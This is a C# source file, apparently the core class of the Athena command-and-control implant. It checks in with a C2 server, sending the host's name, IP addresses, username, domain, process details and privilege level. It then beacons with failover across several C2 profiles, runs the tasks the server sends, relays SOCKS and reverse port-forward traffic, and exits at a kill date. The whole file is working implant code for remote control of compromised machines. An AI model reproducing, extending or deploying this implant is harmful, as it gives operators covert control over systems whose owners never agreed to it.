using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using System.Diagnostics;
using System.Globalization;
using System.Net;
using System.Net.NetworkInformation;

namespace Agent
{
    public class AthenaCore : IAgent, IProfileController
    {
        private const int MaxCheckinRetriesPerProfile = 3;

        private readonly List<IProfile> _profiles;
        private readonly object _profileSwitchLock = new();
        private IAgentConfig config { get; set; }
        private IEnumerable<IAgentMod> mods { get; set; }   
        private ILogger logger { get; set; }
        private ITaskManager taskManager { get; set; }
        private ITokenManager tokenManager { get; set; }
        private IProfile? _profile;
        private int _currentProfileIndex;
        private int? _requestedProfileIndex;
        private bool _hasCheckedIn;
        private volatile bool _receivedTaskingOnActiveProfile;

        //Will need ISocksManager, IRpfwdManager, IForwarderManager
        public AthenaCore(IEnumerable<IProfile> profiles, ITaskManager taskManager, ILogger logger, IAgentConfig config, ITokenManager tokenManager, IEnumerable<IAgentMod> mods)
        {
            _profiles = (profiles ?? Enumerable.Empty<IProfile>()).Where(p => p is not null).ToList();
            this.taskManager = taskManager;
            this.logger = logger;
            this.config = config;
            this.tokenManager = tokenManager;
            this.mods = mods ?? Enumerable.Empty<IAgentMod>();

            this.taskManager?.RegisterProfileController(this);

            if (_profiles.Count > 0)
            {
                SwitchToProfile(0);
            }
        }

        public IReadOnlyList<ProfileStatusOutput> GetProfiles()
        {
            lock (_profileSwitchLock)
            {
                int activeIndex = _requestedProfileIndex ?? _currentProfileIndex;
                var result = new List<ProfileStatusOutput>(_profiles.Count);
                for (int i = 0; i < _profiles.Count; i++)
                {
                    result.Add(new ProfileStatusOutput
                    {
                        Index = i,
                        Name = _profiles[i].Name,
                        Active = i == activeIndex,
                    });
                }

                return result;
            }
        }

        public ProfileSwitchDecision PrepareProfileSwitch(string selector)
        {
            if (_profiles.Count == 0)
            {
                return new ProfileSwitchDecision(false, Error: "No C2 profiles are configured.", ErrorCode: "no_profiles");
            }

            if (string.IsNullOrWhiteSpace(selector))
            {
                return new ProfileSwitchDecision(false, Error: "A target profile name or index is required.", ErrorCode: "invalid_arguments");
            }

            lock (_profileSwitchLock)
            {
                int currentIndex = _requestedProfileIndex ?? _currentProfileIndex;
                if (!TryResolveProfileIndex(selector.Trim(), currentIndex, out int targetIndex, out string? error))
                {
                    return new ProfileSwitchDecision(false, Error: error, ErrorCode: "profile_not_found");
                }

                var output = new ProfileSwitchOutput
                {
                    PreviousIndex = currentIndex,
                    PreviousProfile = _profiles[currentIndex].Name,
                    ActiveIndex = targetIndex,
                    ActiveProfile = _profiles[targetIndex].Name,
                    Switched = targetIndex != currentIndex,
                };

                if (targetIndex == currentIndex)
                {
                    return new ProfileSwitchDecision(true, Output: output, ProfileToStop: null);
                }

                _requestedProfileIndex = targetIndex;
                return new ProfileSwitchDecision(true, Output: output, ProfileToStop: _profile);
            }
        }

        public async Task Start()
        {
            try
            {
                if (!this.CheckKillDate())
                {
                    Environment.Exit(0);
                }

                if (_profiles.Count == 0 || this._profile is null)
                {
                    this.logger.Debug("No profile available to start.");
                    return;
                }

                await this.ApplyMods();

                int consecutiveFailedCheckinProfiles = 0;
                int consecutiveImmediateBeaconFailures = 0;
                while (this.CheckKillDate())
                {
                    if (!_hasCheckedIn)
                    {
                        if (!await TryCheckInCurrentProfileAsync())
                        {
                            consecutiveFailedCheckinProfiles++;
                            if (consecutiveFailedCheckinProfiles >= _profiles.Count)
                            {
                                this.logger.Debug("CheckIn failed after retries.");
                                return;
                            }

                            this.logger.Debug($"CheckIn failed on profile index {_currentProfileIndex}; failing over.");
                            SwitchToProfile(_currentProfileIndex + 1);
                            continue;
                        }

                        _hasCheckedIn = true;
                        consecutiveFailedCheckinProfiles = 0;
                    }

                    _receivedTaskingOnActiveProfile = false;

                    bool beaconFailed;
                    try
                    {
                        await this._profile.StartBeacon();
                        beaconFailed = this._profile.HasBeaconFailed;
                    }
                    catch (Exception e)
                    {
                        this.logger.Debug($"StartBeacon failed on profile index {_currentProfileIndex}: {e.Message}");
                        beaconFailed = true;
                    }

                    if (!this.CheckKillDate())
                    {
                        Environment.Exit(0);
                    }

                    if (TryConsumeRequestedProfileSwitch(out int requestedIndex))
                    {
                        consecutiveImmediateBeaconFailures = 0;
                        this.logger.Debug($"Switching active profile to index {requestedIndex} ({_profiles[requestedIndex].Name}).");
                        SwitchToProfile(requestedIndex);
                        continue;
                    }

                    if (!beaconFailed)
                    {
                        return;
                    }

                    consecutiveImmediateBeaconFailures = _receivedTaskingOnActiveProfile
                        ? 0
                        : consecutiveImmediateBeaconFailures + 1;
                    if (_profiles.Count <= 1 || consecutiveImmediateBeaconFailures >= _profiles.Count)
                    {
                        this.logger.Debug("All profiles exhausted after beacon failures.");
                        return;
                    }

                    await SleepAsync();
                    this.logger.Debug($"Beacon failed on profile index {_currentProfileIndex}; failing over.");
                    SwitchToProfile(_currentProfileIndex + 1);
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"AthenaCore.Start error: {e.Message}");
            }
        }

        private bool TryResolveProfileIndex(string selector, int currentIndex, out int targetIndex, out string? error)
        {
            targetIndex = -1;
            error = null;

            if (int.TryParse(selector, NumberStyles.Integer, CultureInfo.InvariantCulture, out int parsedIndex))
            {
                if (parsedIndex >= 0 && parsedIndex < _profiles.Count)
                {
                    targetIndex = parsedIndex;
                    return true;
                }

                error = $"Profile index {parsedIndex} is out of range. Available profiles: {FormatAvailableProfiles()}.";
                return false;
            }

            int firstMatch = -1;
            for (int i = 0; i < _profiles.Count; i++)
            {
                if (!string.Equals(_profiles[i].Name, selector, StringComparison.OrdinalIgnoreCase))
                {
                    continue;
                }

                if (i != currentIndex)
                {
                    targetIndex = i;
                    return true;
                }

                firstMatch = i;
            }

            if (firstMatch >= 0)
            {
                targetIndex = firstMatch;
                return true;
            }

            error = $"Profile '{selector}' was not found. Available profiles: {FormatAvailableProfiles()}.";
            return false;
        }

        private string FormatAvailableProfiles() =>
            string.Join(", ", _profiles.Select((p, i) => $"{i}:{p.Name}"));

        private bool TryConsumeRequestedProfileSwitch(out int targetIndex)
        {
            lock (_profileSwitchLock)
            {
                if (_requestedProfileIndex is int requested)
                {
                    _requestedProfileIndex = null;
                    targetIndex = requested;
                    return true;
                }

                targetIndex = -1;
                return false;
            }
        }

        private async Task<bool> TryCheckInCurrentProfileAsync()
        {
            for (int attempt = 0; attempt < MaxCheckinRetriesPerProfile; attempt++)
            {
                if (await this.CheckIn())
                {
                    return true;
                }

                if (attempt < MaxCheckinRetriesPerProfile - 1)
                {
                    await SleepAsync();
                }
            }

            return false;
        }

        private Task SleepAsync()
        {
            int delaySeconds = Misc.GetSleep(this.config.sleep, this.config.jitter);
            return delaySeconds > 0 ? Task.Delay(delaySeconds * 1000) : Task.CompletedTask;
        }

        private void SwitchToProfile(int index)
        {
            if (_profiles.Count == 0)
            {
                return;
            }

            lock (_profileSwitchLock)
            {
                int targetIndex = ((index % _profiles.Count) + _profiles.Count) % _profiles.Count;
                IProfile nextProfile = _profiles[targetIndex];
                if (!ReferenceEquals(_profile, nextProfile))
                {
                    if (_profile is not null)
                    {
                        _profile.SetTaskingReceived -= OnTaskingReceived;
                    }

                    _profile = nextProfile;
                    _profile.SetTaskingReceived += OnTaskingReceived;
                }

                _currentProfileIndex = targetIndex;
                _receivedTaskingOnActiveProfile = false;
            }
        }

        private async Task ApplyMods()
        {
            if (this.mods == null)
            {
                return;
            }


            foreach (var mod in mods)
            {
                try
                {
                    await mod.Go();
                }
                catch
                {

                }
            }
        }

        /// <summary>
        /// Perform check-in with the server
        /// </summary>
        public async Task<bool> CheckIn()
        {
            if (_profile is null)
            {
                return false;
            }

            using var currentProcess = Process.GetCurrentProcess();
            string hostName = Environment.MachineName;
            try
            {
                hostName = Dns.GetHostName();
            }
            catch
            {
            }

            Checkin ct = new Checkin()
            {
                action = "checkin",
                ips = this.GetIPAddresses(),
                os = Environment.OSVersion.ToString(),
                user = Environment.UserName,
                host = hostName,
                pid = currentProcess.Id,
                uuid = this.config.uuid,
                architecture = Misc.GetArch(),
                domain = Environment.UserDomainName,
                integrity_level = tokenManager.GetIntegrity(),
                process_name = currentProcess.ProcessName
            };

            try
            {
                CheckinResponse res = await _profile.Checkin(ct);

                if (res is null || res.status != "success")
                {
                    return false;
                }

                this.updateAgentInfo(res);

                return true;

            }
            catch
            {
                return false;
            }
        }

        /// <summary>
        /// Update the agent information on successful checkin
        /// </summary>
        /// <param name="res">CheckIn Response</param>
        private void updateAgentInfo(CheckinResponse res)
        {
            this.config.uuid = res.id;
        }

        private List<string> GetIPAddresses()
        {
            List<string> ipAddresses = new List<string>();
            try
            {
                var netInterface = NetworkInterface.GetAllNetworkInterfaces();

                foreach (var netInf in netInterface)
                {
                    foreach (var ipProp in netInf.GetIPProperties().UnicastAddresses)
                    {
                        ipAddresses.Add(ipProp.Address.ToString());
                    }
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"GetIPAddresses error: {e.Message}");
            }
            return ipAddresses;
        }

        private void OnTaskingReceived(object? sender, TaskingReceivedArgs args)
        {
            try
            {
                if (sender is IProfile sourceProfile && _profile is not null && !ReferenceEquals(sourceProfile, _profile))
                {
                    return;
                }

                if (args?.tasking_response is null)
                {
                    return;
                }

                _receivedTaskingOnActiveProfile = true;

                if (args.tasking_response.socks is { Count: > 0 })
                {
                    _ = this.taskManager.HandleProxyResponses("socks", args.tasking_response.socks);
                }

                if (args.tasking_response.rpfwd is { Count: > 0 })
                {
                    _ = this.taskManager.HandleProxyResponses("rportfwd", args.tasking_response.rpfwd);
                }

                if (args.tasking_response.tasks is not null)
                {
                    foreach (var task in args.tasking_response.tasks)
                    {
                        _ = this.taskManager.StartTaskAsync(new ServerJob(task));
                    }
                }

                if (args.tasking_response.delegates is not null)
                {
                    _ = this.taskManager.HandleDelegateResponses(args.tasking_response.delegates);
                }

                if (args.tasking_response.responses is not null)
                {
                    _ = this.taskManager.HandleServerResponses(args.tasking_response.responses);
                }

                if (args.tasking_response.interactive is not null)
                {
                    _ = this.taskManager.HandleInteractiveResponses(args.tasking_response.interactive);
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"OnTaskingReceived error: {e.Message}");
            }
        }
        //Is this correct?
        private bool CheckKillDate()
        {
            return this.config.killDate > DateTime.Now;
        }
    }
}
